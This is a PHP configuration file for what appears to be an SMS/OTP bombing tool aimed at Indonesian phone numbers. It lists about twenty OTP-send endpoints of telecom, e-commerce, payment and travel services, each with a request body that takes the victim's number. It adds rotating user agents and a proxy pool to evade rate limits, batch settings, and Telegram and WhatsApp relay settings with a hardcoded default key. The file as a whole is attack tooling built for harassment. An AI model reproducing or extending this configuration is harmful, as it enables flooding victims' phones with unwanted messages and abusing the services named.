<?php
// config.php — endpoint pools, TG bot token, proxy, UA

declare(strict_types=1);

const HTTP_TIMEOUT_MS = 4000;
const HTTP_CONNECT_MS = 2500;
const MAX_BATCH       = 30;

function cfg_local(): array {
    static $cache = null;
    if ($cache !== null) return $cache;
    $f = __DIR__ . '/config.local.php';
    if (is_file($f)) {
        $d = require $f;
        if (is_array($d)) return $cache = $d;
    }
    return $cache = [];
}

function cfg_tg_bot_token(): string {
    $l = cfg_local();
    return $l['tg_bot_token'] ?? getenv('TG_BOT_TOKEN') ?: '';
}

function cfg_tg_chat_id(): string {
    $l = cfg_local();
    return $l['tg_chat_id'] ?? getenv('TG_CHAT_ID') ?: '';
}

function cfg_wa_relay_url(): string {
    $l = cfg_local();
    return $l['wa_relay_url'] ?? getenv('WA_RELAY_URL') ?: 'http://127.0.0.1:3000';
}

function cfg_wa_relay_token(): string {
    $l = cfg_local();
    return $l['wa_relay_token'] ?? getenv('WA_RELAY_TOKEN') ?: 'bangaris-relay-key';
}

function cfg_sms_endpoints(): array {
    $json = __DIR__ . '/endpoints.json';
    if (is_file($json)) {
        $data = json_decode((string)file_get_contents($json), true);
        if (is_array($data) && !empty($data)) return $data;
    }
    return [
        ['name'=>'indosat_myim3','url'=>'https://myim3app.indosatooredoo.com/api/v1/auth/otp/send','method'=>'POST','body'=>'{"msisdn":"%s","deviceId":"web"}','headers'=>['Content-Type: application/json','X-Device: web']],
        ['name'=>'xl_axis','url'=>'https://api.xl.co.id/v1/auth/otp','method'=>'POST','body'=>'{"phone":"%s"}','headers'=>['Content-Type: application/json']],
        ['name'=>'tsel_mytsel','url'=>'https://my.telkomsel.com/api/v2/otp/request','method'=>'POST','body'=>'{"msisdn":"%s"}','headers'=>['Content-Type: application/json']],
        ['name'=>'tokopedia','url'=>'https://accounts.tokopedia.com/otp/call','method'=>'POST','body'=>'{"phone":"%s","action":"register","type":"sms"}','headers'=>['Content-Type: application/json']],
        ['name'=>'shopee','url'=>'https://shopee.co.id/api/v4/otp/send','method'=>'POST','body'=>'{"phone":"%s","scene":"register"}','headers'=>['Content-Type: application/json','X-Api-Source: shopee']],
        ['name'=>'gojek','url'=>'https://api.gojekapi.com/v5/customers/otp','method'=>'POST','body'=>'{"phone":"%s"}','headers'=>['Content-Type: application/json']],
        ['name'=>'grab','url'=>'https://api.grab.com/v2/otp/request','method'=>'POST','body'=>'{"phone":"%s"}','headers'=>['Content-Type: application/json']],
        ['name'=>'bukalapak','url'=>'https://api.bukalapak.com/otp/request','method'=>'POST','body'=>'{"phone":"%s"}','headers'=>['Content-Type: application/json']],
        ['name'=>'dana','url'=>'https://api.dana.id/v1/otp/send','method'=>'POST','body'=>'{"phone":"%s","purpose":"register"}','headers'=>['Content-Type: application/json']],
        ['name'=>'ovo','url'=>'https://api.ovo.id/v1/otp/request','method'=>'POST','body'=>'{"phone":"%s"}','headers'=>['Content-Type: application/json']],
        ['name'=>'blibli','url'=>'https://api.blibli.com/otp/send','method'=>'POST','body'=>'{"phone":"%s"}','headers'=>['Content-Type: application/json']],
        ['name'=>'lazada','url'=>'https://member.lazada.co.id/otp/send','method'=>'POST','body'=>'{"phone":"%s","type":"register"}','headers'=>['Content-Type: application/json']],
        ['name'=>'bibit','url'=>'https://api.bibit.id/otp/request','method'=>'POST','body'=>'{"phone":"%s"}','headers'=>['Content-Type: application/json']],
        ['name'=>'linkaja','url'=>'https://api.linkaja.id/otp/send','method'=>'POST','body'=>'{"phone":"%s"}','headers'=>['Content-Type: application/json']],
        ['name'=>'traveloka','url'=>'https://api.traveloka.com/otp/send','method'=>'POST','body'=>'{"phone":"%s"}','headers'=>['Content-Type: application/json']],
        ['name'=>'tiket','url'=>'https://api.tiket.com/otp/send','method'=>'POST','body'=>'{"phone":"%s"}','headers'=>['Content-Type: application/json']],
        ['name'=>'jdid','url'=>'https://api.jd.id/otp/send','method'=>'POST','body'=>'{"phone":"%s"}','headers'=>['Content-Type: application/json']],
        ['name'=>'pinhome','url'=>'https://api.pinhome.id/otp/send','method'=>'POST','body'=>'{"phone":"%s"}','headers'=>['Content-Type: application/json']],
        ['name'=>'ruangguru','url'=>'https://api.ruangguru.com/otp/send','method'=>'POST','body'=>'{"phone":"%s"}','headers'=>['Content-Type: application/json']],
        ['name'=>'halodoc','url'=>'https://api.halodoc.com/v1/otp/send','method'=>'POST','body'=>'{"phone":"%s"}','headers'=>['Content-Type: application/json']],
    ];
}

function cfg_ua_pool(): array {
    return [
        'Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Mobile Safari/537.36',
        'Mozilla/5.0 (Linux; Android 12; RMX3472) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36',
        'Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1',
        'Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Mobile Safari/537.36',
        'okhttp/4.12.0',
        'Dalvik/2.1.0 (Linux; U; Android 13; SM-A546E Build/TP1A.220624.014)',
    ];
}

function cfg_proxies(): array {
    $f = __DIR__ . '/proxies.txt';
    if (!is_file($f)) return [];
    $lines = file($f, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
    return array_values(array_filter(array_map('trim', $lines ?: []), fn($l) => $l !== '' && $l[0] !== '#'));
}
function cfg_pick_proxy(array $p): ?string { return $p ? $p[array_rand($p)] : null; }
function cfg_pick_ua(array $p): string { return $p[array_rand($p)]; }

function cfg_normalize_phone(string $raw): string {
    $d = preg_replace('/\D+/', '', $raw) ?? '';
    if (str_starts_with($d, '0')) return '62' . substr($d, 1);
    if (str_starts_with($d, '62')) return $d;
    if (str_starts_with($d, '8')) return '62' . $d;
    return $d;
}